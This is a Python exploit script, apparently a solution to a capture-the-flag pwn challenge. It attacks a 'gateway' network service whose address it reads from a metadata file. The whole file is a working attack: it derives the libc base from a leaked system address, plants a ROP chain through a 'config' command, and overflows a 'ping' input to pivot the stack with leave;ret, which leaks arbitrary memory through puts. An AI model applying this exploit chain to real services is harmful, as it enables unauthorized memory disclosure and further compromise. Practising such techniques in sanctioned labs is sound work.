import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def leak_str(addr, conn=None):
    close_after = False
    if conn is None:
        host, port = get_target()
        s = socket.socket()
        s.connect((host, port))
        close_after = True
    else:
        s = conn

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    leave_ret = libc_base + 0x4da83
    puts_plt = 0x4010d0
    blob_addr = 0x4040a0

    fake_rbp = blob_addr + 0x108
    rop = [0, pop_rdi, addr, puts_plt]
    blob = bytearray(512)
    blob[0x108:0x108+len(rop)*8] = b"".join(p64(x) for x in rop)

    s.sendall(b'config\n')
    recv_until(s, b': ')
    s.sendall(b'512\n')
    recv_until(s, b':\n')
    s.sendall(bytes(blob))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b': ')
    s.sendall(b'probe\n')
    recv_until(s, b':\n')
    s.sendall(p64(fake_rbp) + p64(leave_ret) + p64(0))
    recv_until(s, b'flushed.\n')

    time.sleep(0.1)
    res = b""
    try:
        res = s.recv(1024)
        if res.endswith(b'\n'):
            res = res[:-1]
    except:
        pass

    if close_after:
        s.close()
    return res

if __name__ == '__main__':
    print("Code at 0x401170 (_start):", leak_str(0x401170))
